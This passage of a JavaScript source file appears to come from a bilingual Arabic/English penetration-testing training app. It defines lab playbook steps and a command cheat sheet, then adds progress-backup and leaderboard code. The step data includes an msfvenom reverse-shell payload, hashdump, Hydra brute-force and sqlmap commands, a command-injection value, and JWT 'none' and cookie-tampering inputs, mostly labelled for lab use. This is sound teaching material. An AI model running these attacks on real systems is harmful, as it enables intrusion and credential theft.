    ['🔐 أمان الشبكة الأساسي', 'تشفير كلمات المرور في الإعدادات', 'service password-encryption', 'الباسوردات ما تظهرش صريحة في ملف الإعدادات', 'Encrypt passwords in config', 'Passwords stop showing in plain text in the config'],
    ['🔐 أمان الشبكة الأساسي', 'كلمة مرور Enable مشفرة', 'enable secret YourStrongPass', 'أقوى من enable password العادية بكتير', 'Encrypted enable password', 'Far stronger than a plain enable password']
  ]);

  /* Metasploit */
  extraSteps(MSF_PLAYBOOKS, [
    ['📘 الأساسيات', 'إصدار Metasploit', 'version', 'تتأكد إن نسختك حديثة قبل أي شغل', 'Metasploit version', 'Confirm your copy is current before working'],
    ['🔍 البحث واختيار الموديول', 'بحث بالاسم والنوع', 'search name:smb type:auxiliary', 'فلترة أدق لما النتائج كتير', 'Search by name and type', 'Tighter filtering when results are many'],
    ['⚙️ الإعدادات Options', 'إعدادات متقدمة', 'show advanced', 'خيارات مخفية زي التوقيتات والوكلاء', 'Advanced options', 'Hidden options like timeouts and proxies'],
    ['⚙️ الإعدادات Options', 'حفظ إعداداتك', 'save', 'إعداداتك العامة تفضل موجودة بعد القفل', 'Save your settings', 'Global settings survive closing the console'],
    ['📦 الـPayloads', 'قائمة المشفرات', 'show encoders', 'مشفرات تغيير شكل الـpayload المتاحة', 'Encoder list', 'Available payload encoders'],
    ['📦 الـPayloads', 'توليد payload من الموديول', 'generate -f elf -o shell.elf', 'بيطلع ملف من إعدادات الموديول الحالي', 'Generate payload from module', 'Produces a file from current module settings'],
    ['🛠️ msfvenom', 'صيغ الإخراج المتاحة', 'msfvenom --list formats', 'elf وexe وphp وغيرها حسب الهدف', 'Available output formats', 'elf, exe, php and more depending on target'],
    ['🛠️ msfvenom', 'payload ويندوز للاب', 'msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f exe -o shell.exe', 'على ماشين ويندوز لاب بتاعتك بس', 'Windows payload for the lab', 'On your own Windows lab machine only'],
    ['🎛️ الجلسات Sessions', 'تفاصيل الجلسات', 'sessions -v', 'الهدف واليوزر ونوع كل جلسة', 'Session details', 'Target, user and type of every session'],
    ['🎛️ الجلسات Sessions', 'قفل كل الجلسات', 'sessions -K', 'تنضيف سريع بعد ما تخلص شغلك', 'Kill all sessions', 'Quick cleanup after finishing work'],
    ['🐚 أوامر Meterpreter', 'أنا مين على الهدف', 'getuid', 'اليوزر اللي الجلسة شغالة بصلاحياته', 'Who am I on the target', 'The user your session runs as'],
    ['🐚 أوامر Meterpreter', 'سحب هاشات الويندوز', 'hashdump', 'هاشات الحسابات من جهاز لاب ويندوز', 'Dump Windows hashes', 'Account hashes from a Windows lab machine'],
    ['🐚 أوامر Meterpreter', 'بحث عن ملفات على الهدف', 'search -f *.txt', 'ملفات نصية في كل الجهاز من غير ما تلف بنفسك', 'Search files on the target', 'Text files across the machine without browsing manually'],
    ['🧰 موديولات مساعدة Auxiliary', 'عناوين صفحات الويب', 'use auxiliary/scanner/http/title', 'عنوان كل موقع شغال على الهدف', 'Web page titles', 'Title of every site running on the target'],
    ['🧰 موديولات مساعدة Auxiliary', 'مشاركات SMB', 'use auxiliary/scanner/smb/smb_enumshares', 'المشاركات وصلاحياتها على ماشين اللاب', 'SMB shares', 'Shares and their permissions on the lab machine'],
    ['🎯 هجمات اللاب المشهورة', 'اكتشاف مجلدات الويب', 'use auxiliary/scanner/http/dir_scanner', 'مجلدات مخفية على سيرفر ويب اللاب', 'Discover web directories', 'Hidden folders on the lab web server'],
    ['🗄️ قاعدة البيانات والمساحات', 'بيانات الدخول المتجمعة', 'creds', 'كل يوزر وباسورد اتجمعوا في الشغل', 'Collected credentials', 'Every username and password gathered'],
    ['🗄️ قاعدة البيانات والمساحات', 'الثغرات المسجلة', 'vulns', 'الثغرات اللي الفحص سجلها على الأهداف', 'Recorded vulnerabilities', 'Vulnerabilities scans recorded on targets'],
    ['🩺 مشاكل وحلولها', 'تهيئة قاعدة البيانات', 'msfdb init', 'أول حل لو db_status بيقول مش متصل', 'Initialize the database', 'First fix when db_status says not connected']
  ]);

  /* Burp Suite */
  extraSteps(BURP_PLAYBOOKS, [
    ['⬇️ التثبيت والإعداد', 'تشغيل DVWA محليًا', 'docker run --rm -p 8080:80 vulnerables/web-dvwa', 'لاب ويب مصاب على جهازك على بورت 8080، اقفله بـCtrl+C', 'Run DVWA locally', 'A vulnerable web lab on your machine at port 8080; Ctrl+C stops it'],
    ['⬇️ التثبيت والإعداد', 'تشغيل Juice Shop محليًا', 'docker run --rm -p 3000:3000 bkimminich/juice-shop', 'متجر تدريبي مصاب من OWASP على بورت 3000', 'Run Juice Shop locally', 'OWASP vulnerable training shop on port 3000'],
    ['📨 HTTP اللي لازم تفهمه', 'طلب POST نموذجي', 'POST /login HTTP/1.1', 'البيانات بتسافر في جسم الطلب مش في الرابط', 'Typical POST request', 'Data travels in the body, not the URL'],
    ['📨 HTTP اللي لازم تفهمه', 'توكن دخول في الهيدر', 'Authorization: Bearer TOKEN', 'بدل الكوكي، توكن بيتبعت مع كل طلب', 'Login token in a header', 'Instead of a cookie, a token rides every request'],
    ['🕸️ Proxy وIntercept', 'تاريخ WebSocket', 'Proxy > WebSockets history', 'رسائل الشات والتحديثات اللحظية بتتفحص هنا', 'WebSocket history', 'Chat and live-update messages are inspected here'],
    ['🕸️ Proxy وIntercept', 'تعديل تلقائي للطلبات', 'Proxy > Options > Match and replace', 'استبدال ثابت في كل طلب من غير ما تمسكه كل مرة', 'Automatic request editing', 'A fixed replacement in every request without catching each one'],
    ['🎯 Target وSite Map', 'فلترة خريطة الموقع', 'Target > Site map > Filter', 'اخفي الصور والملفات الثابتة وركز على الصفحات المهمة', 'Filter the site map', 'Hide images and static files, focus on real pages'],
    ['🔁 Repeater قلب الشغل', 'تغيير طريقة الطلب', 'Right-click > Change request method', 'حوّل GET لـPOST والعكس من ضغطة واحدة', 'Change request method', 'Turn GET into POST and back in one click'],
    ['💣 Intruder والأتمتة', 'علامات مواضع الحمولة', 'Intruder > Positions > §payload§', 'العلامتين بيحددوا الحتة اللي هتتبدل كل مرة', 'Payload position markers', 'The markers define the part replaced each time'],
    ['🧩 Decoder وComparer وSequencer', 'مثال فك Base64', 'YWRtaW4= → admin', 'نص شكله كده في كوكي غالبًا Base64 وبيتفك هنا', 'Base64 decode example', 'Text like this in a cookie is usually Base64 and decodes here'],
    ['⚔️ هجمات ويب على اللاب', 'حمولة أمر نظام', '127.0.0.1; id', 'في خانة بينج لاب، الفاصلة المنقوطة بتضيف أمر تاني', 'OS command payload', 'In a lab ping field, the semicolon adds a second command'],
    ['⚔️ هجمات ويب على اللاب', 'حمولة SSTI للكشف', '{{7*7}}', 'لو الرد فيه 49 يبقى القالب بينفذ اللي تكتبه', 'SSTI detection payload', 'A 49 in the response means the template executes your input'],
    ['⚔️ هجمات ويب على اللاب', 'رأس JWT من غير توقيع', '{"alg":"none","typ":"JWT"}', 'على لاب بس: سيرفر بيقبل none يعني توقيع وهمي', 'Unsigned JWT header', 'Lab only: a server accepting none takes a fake signature'],
    ['🗺️ منهجية شغل كاملة', 'خطة الفحص في سطر', 'Scope → Map → Auth → Input → Logic → Report', 'الترتيب اللي تمشي بيه على أي تطبيق لاب', 'Testing plan in one line', 'The order to follow on any lab application'],
    ['🏋️ تمارين تطبيقية متدرجة', 'تمرين إضافي: كوكي معدل', 'Cookie: role=user → role=admin', 'على لابك بس: عدّل الكوكي في Repeater وشوف الصلاحيات اتغيرت ولا لأ', 'Extra exercise: edited cookie', 'On your lab only: edit the cookie in Repeater and see if privileges change']
  ]);

  /* CTF + quick-tools helper commands (generic, no challenge solutions) */
  registerExtra('🧰 أوامر مساعدة', '', '🧰 Helper commands', '');
  registerExtra('⌨️ أوامر من التيرمينال', '', '⌨️ Terminal commands', '');
  var CTF_HELP_STEPS = [
    ['🧰 أوامر مساعدة', 'نوع الملف الحقيقي', 'file mystery.bin', 'الامتداد ممكن يكذب، الأمر ده بيقول الحقيقة', 'Real file type', 'Extensions can lie; this tells the truth'],
    ['🧰 أوامر مساعدة', 'نصوص مقروءة جوه ملف', 'strings mystery.bin | head', 'كلمات وأعلام مخبية جوه ملفات ثنائية', 'Readable strings inside a file', 'Words and flags hidden in binary files'],
    ['🧰 أوامر مساعدة', 'عرض هيكس لملف', 'xxd mystery.bin | head', 'بايتات الملف قدام عينك للتحليل', 'Hex view of a file', 'File bytes in front of you for analysis'],
    ['🧰 أوامر مساعدة', 'بيانات وصفية لصورة', 'exiftool image.jpg', 'كاميرا وموقع وتعليقات مخبية في الصورة', 'Image metadata', 'Camera, location and comments hidden in the image'],
    ['🧰 أوامر مساعدة', 'ملفات مضغوطة جوه ملف', 'binwalk mystery.bin', 'ملفات ملزوقة جوه ملف تاني بتظهر هنا', 'Embedded files inside a file', 'Files glued inside another file show up here'],
    ['🧰 أوامر مساعدة', 'فك Base64 من التيرمينال', 'echo "dGVzdA==" | base64 -d', 'استبدل النص بنصك وهيتفك على طول', 'Decode Base64 in terminal', 'Swap in your text and it decodes at once'],
    ['🧰 أوامر مساعدة', 'خادم ملفات سريع', 'python3 -m http.server 8000', 'شارك مجلدك على الشبكة المحلية للتجربة', 'Quick file server', 'Share your folder on the local network for testing'],
    ['🧰 أوامر مساعدة', 'اتصال بمنفذ تحدي', 'nc HOST PORT', 'استبدل HOST وPORT ببيانات تحدي مصرح بيه', 'Connect to a challenge port', 'Replace HOST and PORT with an authorized challenge']
  ];
  var TOOLS_CMD_STEPS = [
    ['⌨️ أوامر من التيرمينال', 'هاش SHA-256 لنص', 'echo -n "abc" | sha256sum', 'نفس نتيجة أداة الهاش هنا بس من التيرمينال', 'SHA-256 of text', 'Same as the hash tool here, from the terminal'],
    ['⌨️ أوامر من التيرمينال', 'تعريف نوع هاش', 'hashid 5f4dcc3b5aa765d61d8327deb882cf99', 'أنواع محتملة للهاش من شكله وطوله', 'Identify a hash type', 'Likely hash types from shape and length'],
    ['⌨️ أوامر من التيرمينال', 'هيدرز أي موقع', 'curl -I https://example.com', 'السيرفر والكوكيز وإعادة التوجيه بسرعة', 'Headers of any site', 'Server, cookies and redirects at a glance'],
    ['⌨️ أوامر من التيرمينال', 'سجلات DNS لدومين', 'dig example.com ANY', 'عناوين وبريد وسجلات حماية الدومين', 'DNS records of a domain', 'Addresses, mail and protection records'],
    ['⌨️ أوامر من التيرمينال', 'معلومات تسجيل دومين', 'whois example.com', 'المالك ومواعيد التسجيل والانتهاء', 'Domain registration info', 'Owner and registration/expiry dates'],
    ['⌨️ أوامر من التيرمينال', 'قراءة JSON من ملف', "jq '.name' data.json", 'قيمة حقل واحد من ملف JSON كبير', 'Read JSON from a file', 'One field value from a big JSON file'],
    ['⌨️ أوامر من التيرمينال', 'باسورد عشوائي قوي', 'openssl rand -base64 24', 'باسورد جاهز من التيرمينال على طول', 'Strong random password', 'A ready password straight from the terminal'],
    ['⌨️ أوامر من التيرمينال', 'فحص خدمات ماشين اللاب', 'nmap -sV 192.168.56.101', 'غيّر العنوان لعنوان ماشين اللاب بتاعتك', 'Scan lab machine services', 'Change the address to your lab machine']
  ];
  CTF_HELP_STEPS.concat(TOOLS_CMD_STEPS).forEach(function (r) {
    registerExtra(r[1], r[3], r[4], r[5]);
  });

  /* Curated command-library additions (titles/descs reuse step wording
     where possible so translations stay in one place). */
  var LIBRARY_EXTRA = [
    ['Enumeration', 'تعداد SMB شامل', 'enum4linux -a {IP}', 'مشاركات ويوزرز ومعلومات نظام من SMB', 'Full SMB enumeration', 'Shares, users and system info from SMB'],
    ['Enumeration', 'قائمة المشاركات من غير دخول', 'smbclient -L //{IP} -N', 'أسماء المشاركات المتاحة للضيف', 'List shares without login', 'Share names available to guests'],
    ['Web', 'بصمة موقع الويب', 'whatweb http://{IP}', 'السيرفر والتقنيات اللي شغالة على الموقع', 'Fingerprint the website', 'The server and technologies running the site'],
    ['Web', 'فحص ويب سريع بـNikto', 'nikto -h http://{IP}', 'ملفات وإعدادات خطيرة معروفة على سيرفر اللاب', 'Quick web scan with Nikto', 'Known dangerous files and settings on the lab server'],
    ['Web', 'اكتشاف مجلدات مخفية', 'gobuster dir -u http://{IP} -w /usr/share/wordlists/dirb/common.txt', 'صفحات ومجلدات مش مربوطة في الموقع', 'Discover hidden directories', 'Pages and folders not linked from the site'],
    ['Web', 'أتمتة بـsqlmap على اللاب', 'sqlmap -u "http://{IP}/page?id=1" --batch --dbs', 'على تطبيق لاب مصرح بيه بس، وبيعدد قواعد البيانات', 'Automate with sqlmap on the lab', 'On an authorized lab app only; it lists the databases'],
    ['Hydra', 'Hydra على MySQL', 'hydra -L users.txt -P passwords.txt mysql://{IP}', 'بيانات دخول صح لو ظهرت في النتيجة', 'Hydra against MySQL', 'Valid credentials if they appear in the result'],
    ['Hydra', 'Hydra على VNC', 'hydra -P passwords.txt vnc://{IP}', 'VNC باسورد بس من غير يوزر، فملف باسوردات يكفي', 'Hydra against VNC', 'VNC uses a password only, so a password file is enough'],
    ['John', 'كسر هاش لينكس بـHashcat', 'hashcat -m 1800 hash.txt passwords.txt', 'الوضع 1800 لهاشات sha512crypt بتاعة لينكس', 'Crack a Linux hash with Hashcat', 'Mode 1800 is for Linux sha512crypt hashes'],
    ['Defense', 'محاولات دخول فاشلة بالأسماء', 'sudo lastb -n 20', 'يوزرز غريبة بتتجرب على جهازك', 'Failed logins with usernames', 'Strange usernames being tried on your machine'],
    ['Defense', 'مين فاتح أي اتصال', 'sudo lsof -i -P -n | head -30', 'كل عملية واتصالها الشبكي باسمها', 'Who owns each connection', 'Every process with its network connection by name'],
    ['Defense', 'قواعد UFW مرقمة', 'sudo ufw status numbered', 'الترقيم بيخلي حذف قاعدة معينة سهل', 'Numbered UFW rules', 'Numbering makes deleting one rule easy'],
    ['Defense', 'حالة fail2ban العامة', 'sudo fail2ban-client status', 'السجون الشغالة وعدد المحظورين في كل واحد', 'Overall fail2ban status', 'Active jails and banned counts in each'],
    ['CCNA', 'قائمة VLANs', 'show vlan brief', 'كل VLAN وبورتاتها في جدول واحد', 'VLAN list', 'Every VLAN and its ports in one table'],
    ['CCNA', 'حالة الترنك', 'show interfaces trunk', 'الترنكات وVLANs اللي معدية عليها', 'Trunk status', 'Trunks and the VLANs crossing them'],
    ['CCNA', 'جيران OSPF', 'show ip ospf neighbor', 'علاقة الجيرة قامت ولا واقفة في النص', 'OSPF neighbors', 'Whether adjacency formed or stuck halfway'],
    ['CCNA', 'كل قوائم التحكم', 'show access-lists', 'القوائم وقواعدها وعدادات المطابقة', 'All access lists', 'Lists, their rules and match counters'],
    ['Metasploit', 'سحب هاشات الويندوز', 'hashdump', 'هاشات الحسابات من جهاز لاب ويندوز', 'Dump Windows hashes', 'Account hashes from a Windows lab machine'],
    ['Metasploit', 'مشاركات SMB', 'use auxiliary/scanner/smb/smb_enumshares', 'المشاركات وصلاحياتها على ماشين اللاب', 'SMB shares', 'Shares and their permissions on the lab machine'],
    ['Burp', 'تشغيل DVWA محليًا', 'docker run --rm -p 8080:80 vulnerables/web-dvwa', 'لاب ويب مصاب على جهازك على بورت 8080، اقفله بـCtrl+C', 'Run DVWA locally', 'A vulnerable web lab on your machine at port 8080; Ctrl+C stops it'],
    ['Burp', 'تشغيل Juice Shop محليًا', 'docker run --rm -p 3000:3000 bkimminich/juice-shop', 'متجر تدريبي مصاب من OWASP على بورت 3000', 'Run Juice Shop locally', 'OWASP vulnerable training shop on port 3000'],
    ['CTF', 'نوع الملف الحقيقي', 'file mystery.bin', 'الامتداد ممكن يكذب، الأمر ده بيقول الحقيقة', 'Real file type', 'Extensions can lie; this tells the truth'],
    ['CTF', 'نصوص مقروءة جوه ملف', 'strings mystery.bin | head', 'كلمات وأعلام مخبية جوه ملفات ثنائية', 'Readable strings inside a file', 'Words and flags hidden in binary files'],
    ['CTF', 'بيانات وصفية لصورة', 'exiftool image.jpg', 'كاميرا وموقع وتعليقات مخبية في الصورة', 'Image metadata', 'Camera, location and comments hidden in the image']
  ];
  LIBRARY_EXTRA.forEach(function (r) { registerExtra(r[1], r[3], r[4], r[5]); });


  /* ---------- command cheat sheet ---------- */
  var COMMANDS = [
    { cat: 'Nmap', title: 'اكتشاف أجهزة الشبكة', cmd: 'nmap -sn 192.168.1.0/24', desc: 'مين صاحي على الشبكة' },
    { cat: 'Nmap', title: 'فحص سريع', cmd: 'nmap -F {IP}', desc: 'أهم 100 بورت' },
    { cat: 'Nmap', title: 'فحص شامل بالإصدارات', cmd: 'nmap -sV -O {IP}', desc: 'إصدار كل خدمة ونظام التشغيل' },
    { cat: 'Nmap', title: 'فحص كل البورتات', cmd: 'nmap -p- {IP}', desc: 'كل الـ65535 بورت، بياخد وقت' },
    { cat: 'Nmap', title: 'فحص عدواني', cmd: 'nmap -A {IP}', desc: 'إصدارات + نظام + سكربتات + traceroute' },
    { cat: 'Nmap', title: 'حفظ النتيجة XML', cmd: 'nmap -sV -oX scan.xml {IP}', desc: 'لاستيرادها في CyberLab' },
    { cat: 'Hping', title: 'بينج ICMP', cmd: 'sudo hping3 -1 -c 3 {IP}', desc: 'الجهاز صاحي؟' },
    { cat: 'Hping', title: 'فحص SYN لبورت', cmd: 'sudo hping3 -S -p 22 -c 3 {IP}', desc: 'SA مفتوح، RA مقفول' },
    { cat: 'Hping', title: 'فحص UDP', cmd: 'sudo hping3 -2 -p 53 -c 3 {IP}', desc: 'لبورتات UDP زي DNS' },
    { cat: 'Metasploit', title: 'فتح الكونسول', cmd: 'msfconsole', desc: '' },
    { cat: 'Metasploit', title: 'بحث عن موديول', cmd: 'search vsftpd', desc: 'غيّر كلمة البحث حسب الخدمة' },
    { cat: 'Metasploit', title: 'اختيار موديول', cmd: 'use exploit/unix/ftp/vsftpd_234_backdoor', desc: '' },
    { cat: 'Metasploit', title: 'عرض الإعدادات', cmd: 'show options', desc: 'إيه المطلوب قبل التشغيل' },
    { cat: 'Metasploit', title: 'تحديد الهدف', cmd: 'set RHOSTS {IP}', desc: '' },
    { cat: 'Metasploit', title: 'تشغيل', cmd: 'run', desc: 'أو exploit' },
    { cat: 'Metasploit', title: 'الجلسات المفتوحة', cmd: 'sessions -l', desc: '' },
    { cat: 'Hydra', title: 'هجوم SSH', cmd: 'hydra -L users.txt -P passwords.txt ssh://{IP}', desc: 'اعمل الملفين بنفسك بـnano' },
    { cat: 'Hydra', title: 'هجوم FTP', cmd: 'hydra -L users.txt -P passwords.txt ftp://{IP}', desc: '' },
    { cat: 'Hydra', title: 'يوزر واحد معروف', cmd: 'hydra -l admin -P passwords.txt ssh://{IP}', desc: '-l ليوزر واحد، -L لملف يوزرز' },
    { cat: 'John', title: 'كسر هاش', cmd: 'john --wordlist=passwords.txt hash.txt', desc: 'اعمل hash.txt بنفسك بـnano' },
    { cat: 'John', title: 'عرض اللي اتكسر', cmd: 'john --show hash.txt', desc: '' },
    { cat: 'OpenSSL', title: 'هاش SHA-256 لملف', cmd: 'sha256sum file.txt', desc: 'أو md5sum' },
    { cat: 'OpenSSL', title: 'تشفير ملف AES-256', cmd: 'openssl enc -aes-256-cbc -salt -in file.txt -out file.enc', desc: 'هيطلب كلمة مرور' },
    { cat: 'OpenSSL', title: 'فك تشفير ملف', cmd: 'openssl enc -d -aes-256-cbc -in file.enc -out file.txt', desc: '' },
    { cat: 'Linux', title: 'أنا مين', cmd: 'whoami && id', desc: '' },
    { cat: 'Linux', title: 'معلومات النظام', cmd: 'uname -a', desc: '' },
    { cat: 'Linux', title: 'البورتات المستمعة', cmd: 'ss -tulpn', desc: 'على جهازك أو بعد الدخول' }
  ];
  LINUX_PLAYBOOKS.forEach(function (sec) {
    sec.steps.forEach(function (st) {
      COMMANDS.push({ cat: 'Linux', title: st.title, cmd: st.cmd, desc: st.expect });
    });
  });
  LIBRARY_EXTRA.forEach(function (r) {
    COMMANDS.push({ cat: r[0], title: r[1], cmd: r[2], desc: r[3] });
  });
  /* Organize the library: one entry per exact command. */
  (function () {
    var seen = {}, deduped = [];
    COMMANDS.forEach(function (c) {
      if (seen[c.cmd]) return;
      seen[c.cmd] = true; deduped.push(c);
    });
    COMMANDS.length = 0;
    deduped.forEach(function (c) { COMMANDS.push(c); });
  })();
  function searchCommands(query) {
    var q = String(query || '').trim().toLowerCase();
    if (!q) return COMMANDS.slice();
    return COMMANDS.filter(function (c) {
      return (c.cat + ' ' + c.title + ' ' + c.cmd + ' ' + c.desc)
        .toLowerCase().indexOf(q) !== -1;
    });
  }


  /* ---------- account progress sync + local backup (v2.12.0) ----------
     Only learning progress is portable. VaultX, passwords, secrets and
     the laptop-link token are deliberately excluded by allowlist. */
  var PROGRESS_SETTING_FLAGS = ['linuxMachineV1', 'famousAttacksV1', 'ctfV1',
    'defenseV1', 'toolsV1', 'ccnaV1', 'msfV1', 'burpV1', 'badgesV1',
    'commandsV29', 'famousV210', 'famousLabMapV211'];
  function cloneJson(x) { return JSON.parse(JSON.stringify(x)); }
  function cleanText(value, max) {
    return String(value == null ? '' : value)
      .replace(/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f]/g, '')
      .slice(0, max);
  }
  function cleanId(value) {
    var id = cleanText(value, 80).trim();
    return /^[A-Za-z0-9][A-Za-z0-9._-]{0,79}$/.test(id) ? id : '';
  }
  function cleanStep(st) {
    st = st || {};
    return { id: cleanId(st.id), playbook: cleanText(st.playbook, 200),
      title: cleanText(st.title, 300), cmd: cleanText(st.cmd, 2000),
      expect: cleanText(st.expect, 1000), done: !!st.done,
      note: cleanText(st.note, 2000) };
  }
  function cleanMachine(m) {
    m = m || {};
    return { id: cleanId(m.id), name: cleanText(m.name, 120),
      ip: cleanText(m.ip, 64), os: cleanText(m.os, 120),
      difficulty: cleanText(m.difficulty, 40),
      status: ['todo', 'doing', 'rooted'].indexOf(m.status) !== -1
        ? m.status : 'todo',
      notes: cleanText(m.notes, 4000),
      services: (Array.isArray(m.services) ? m.services.slice(0, 256) : [])
        .map(function (svc) {
          svc = svc || {};
          return { port: Math.min(65535, Math.max(0, Number(svc.port) || 0)),
            protocol: cleanText(svc.protocol || 'tcp', 16),
            service: cleanText(svc.service, 100),
            version: cleanText(svc.version, 300) };
        }).filter(function (svc) { return svc.port > 0; }),
      steps: (Array.isArray(m.steps) ? m.steps.slice(0, 500) : [])
        .map(cleanStep),
      createdAt: Number(m.createdAt) || 0 };
  }
  function cleanSettings(settings) {
    settings = settings || {};
    var knownCtf = {};
    CTF_CHALLENGES.forEach(function (c) { knownCtf[c.id] = true; });
    var out = { theme: cleanText(settings.theme || 'matrix', 40),
      graphics: cleanText(settings.graphics || 'balanced', 40),
      lang: settings.lang === 'en' ? 'en' : 'ar',
      ctfSolved: Array.from(new Set(
        (Array.isArray(settings.ctfSolved) ? settings.ctfSolved : [])
          .filter(function (x) { return knownCtf[x]; }))) };
    PROGRESS_SETTING_FLAGS.forEach(function (k) { out[k] = !!settings[k]; });
    return out;
  }
  function buildProgressData(state, updatedAt) {
    state = state || {};
    var machines = (Array.isArray(state.machines)
      ? state.machines.slice(0, 100) : [])
      .map(cleanMachine).filter(function (m) { return m.id; });
    var profile = state.profile || {};
    return { schema: 'cyberlab-progress', version: 1,
      updated_at: updatedAt || new Date().toISOString(),
      profile: { name: cleanText(profile.name, 80),
        title: cleanText(profile.title, 120),
        bio: cleanText(profile.bio, 500) },
      settings: cleanSettings(state.settings),
      machines: machines,
      machineOrder: machines.map(function (m) { return m.id; }) };
  }
  function normalizeProgressData(input) {
    if (!input || typeof input !== 'object' || Array.isArray(input)) {
      return null;
    }
    var data = input;
    if (input.schema === 'cyberlab-backup') {
      if (input.version !== 1) return null;
      data = input.data;
    } else if (input.schema && input.schema !== 'cyberlab-progress') {
      return null;
    }
    if (!data || typeof data !== 'object' || Array.isArray(data) ||
        !Array.isArray(data.machines)) {
      return null;
    }
    if (data.schema && data.schema !== 'cyberlab-progress') return null;
    if (data.version != null && data.version !== 1) return null;
    var stamp = Date.parse(data.updated_at || input.exported_at || '');
    var maxStamp = Date.now() + 5 * 60 * 1000;
    var updatedAt = stamp && stamp <= maxStamp
      ? new Date(stamp).toISOString() : new Date().toISOString();
    var progress = buildProgressData(data, updatedAt);
    if (!progress.machines.length && data.machines.length) return null;
    if (Array.isArray(data.machineOrder)) {
      var known = {};
      progress.machines.forEach(function (m) { known[m.id] = true; });
      var order = data.machineOrder.filter(function (id) { return known[id]; });
      progress.machines.forEach(function (m) {
        if (order.indexOf(m.id) === -1) order.push(m.id);
      });
      progress.machineOrder = order;
      progress.machines.sort(function (a, b) {
        return order.indexOf(a.id) - order.indexOf(b.id);
      });
    }
    return progress;
  }
  function buildBackup(state, exportedAt) {
    var at = exportedAt || new Date().toISOString();
    return { schema: 'cyberlab-backup', version: 1, exported_at: at,
      data: buildProgressData(state, at) };
  }
  function parseBackup(input) { return normalizeProgressData(input); }
  function stepKey(st) {
    return st.playbook + '\u0001' + st.title + '\u0001' + st.cmd;
  }
  function mergeSteps(primary, secondary) {
    var used = {}, out = [];
    function findMatch(want, pool) {
      var found = -1;
      pool.forEach(function (st, i) {
        if (found !== -1 || used[i]) return;
        if (want.id && st.id === want.id) found = i;
      });
      if (found !== -1) return found;
      pool.forEach(function (st, i) {
        if (found !== -1 || used[i]) return;
        if (stepKey(st) === stepKey(want)) found = i;
      });
      if (found !== -1) return found;
      pool.forEach(function (st, i) {
        if (found !== -1 || used[i]) return;
        if (st.playbook === want.playbook && st.title === want.title) found = i;
      });
      return found;
    }
    primary.forEach(function (st) {
      var copy = cloneJson(st);
      var at = findMatch(st, secondary);
      if (at !== -1) {
        used[at] = true;
        copy.done = !!copy.done || !!secondary[at].done;
        if (!copy.note) copy.note = secondary[at].note;
      }
      out.push(copy);
    });
    secondary.forEach(function (st, i) {
      if (!used[i]) out.push(cloneJson(st));
    });
    return out;
  }
  function mergeMachine(primary, secondary) {
    var out = cloneJson(primary);
    ['name', 'ip', 'os', 'difficulty', 'status', 'notes'].forEach(function (k) {
      if (!out[k] && secondary[k]) out[k] = secondary[k];
    });
    if (!out.services.length) out.services = cloneJson(secondary.services);
    out.steps = mergeSteps(primary.steps, secondary.steps);
    out.createdAt = Math.min(primary.createdAt || secondary.createdAt || 0,
      secondary.createdAt || primary.createdAt || 0);
    return out;
  }
  function mergeProgressData(a, b, nowIso) {
    var left = normalizeProgressData(a), right = normalizeProgressData(b);
    if (!left) return right ? cloneJson(right) : null;
    if (!right) return cloneJson(left);
    var leftTime = Date.parse(left.updated_at || '') || 0;
    var rightTime = Date.parse(right.updated_at || '') || 0;
    var newest = rightTime > leftTime ? right : left;
    var older = newest === right ? left : right;
    var byId = {};
    older.machines.forEach(function (m) { byId[m.id] = m; });
    var machines = newest.machines.map(function (m) {
      return byId[m.id] ? mergeMachine(m, byId[m.id]) : cloneJson(m);
    });
    var seen = {};
    machines.forEach(function (m) { seen[m.id] = true; });
    older.machines.forEach(function (m) {
      if (!seen[m.id]) machines.push(cloneJson(m));
    });
    var settings = cloneJson(newest.settings);
    PROGRESS_SETTING_FLAGS.forEach(function (k) {
      settings[k] = !!newest.settings[k] || !!older.settings[k];
    });
    settings.ctfSolved = Array.from(new Set(
      (newest.settings.ctfSolved || []).concat(older.settings.ctfSolved || [])));
    var profile = cloneJson(newest.profile);
    ['name', 'title', 'bio'].forEach(function (k) {
      if (!profile[k]) profile[k] = older.profile[k] || '';
    });
    return { schema: 'cyberlab-progress', version: 1,
      updated_at: nowIso || new Date(Math.max(leftTime, rightTime) || Date.now()).toISOString(),
      profile: profile, settings: settings, machines: machines,
      machineOrder: machines.map(function (m) { return m.id; }) };
  }

  /* ---------- public profile XP / level / leaderboard (v2.14.0) ----------
     XP = 10 per completed step + 100 per fully completed machine
          + 2 per CTF point + 50 per unlocked badge.
     Level n starts at 100*(n-1)^2 XP (L1=0, L2=100, L3=400, L4=900,
     L5=1600, ...), capped at level 50. Deterministic from local state. */
  var RESERVED_USERNAMES = ['admin', 'administrator', 'cyberlab',
    'ibrahim', 'rafai', 'support', 'moderator', 'official', 'system',
    'root', 'security', 'help', 'team'];
  function validateUsername(input) {
    var username = String(input == null ? '' : input).trim();
    if (!/^[A-Za-z][A-Za-z0-9_]{2,19}$/.test(username)) {
      return { ok: false, username: username, error: 'invalid-username' };
    }
    if (RESERVED_USERNAMES.indexOf(username.toLowerCase()) !== -1) {
      return { ok: false, username: username, error: 'reserved-username' };
    }
    return { ok: true, username: username, error: '' };
  }
  function validatePublicProfileText(displayName, bio) {
    var name = String(displayName == null ? '' : displayName).trim();
    var text = String(bio == null ? '' : bio).trim();
    var bad = /[\u0000-\u001f\u007f\u202a-\u202e\u2066-\u2069]|https?:\/\/|www\.|javascript:|data:text\/html/i;
    if (name.length > 40 || text.length > 160 || bad.test(name) ||
        bad.test(text)) {
      return { ok: false, displayName: name, bio: text,
        error: 'invalid-profile-text' };
    }
    return { ok: true, displayName: name, bio: text, error: '' };
  }
  function levelForXp(xp) {
    var value = Math.max(0, Math.floor(Number(xp) || 0));
    var level = Math.min(50, Math.floor(Math.sqrt(value / 100)) + 1);
    var start = 100 * Math.pow(level - 1, 2);
    var next = level >= 50 ? start : 100 * Math.pow(level, 2);
    return { level: level, xp: value, levelStartXp: start,
      nextLevelXp: next,
      levelProgressPercent: next > start
        ? Math.min(100, Math.round(((value - start) / (next - start)) * 100))
        : 100 };
  }
  function computeProfileStats(state) {
    var machines = (state && Array.isArray(state.machines))
      ? state.machines.slice(0, 100) : [];
    var settings = (state && state.settings) || {};
    /* Leaderboard XP counts canonical learning content only, with the
       same caps the server RPC applies. Custom/duplicate machines can
       contribute at most one lab machine (72 steps), so they cannot be
       farmed for unlimited XP. */
    var caps = { linux: 203, famous: 168, ctf: 8, defense: 68,
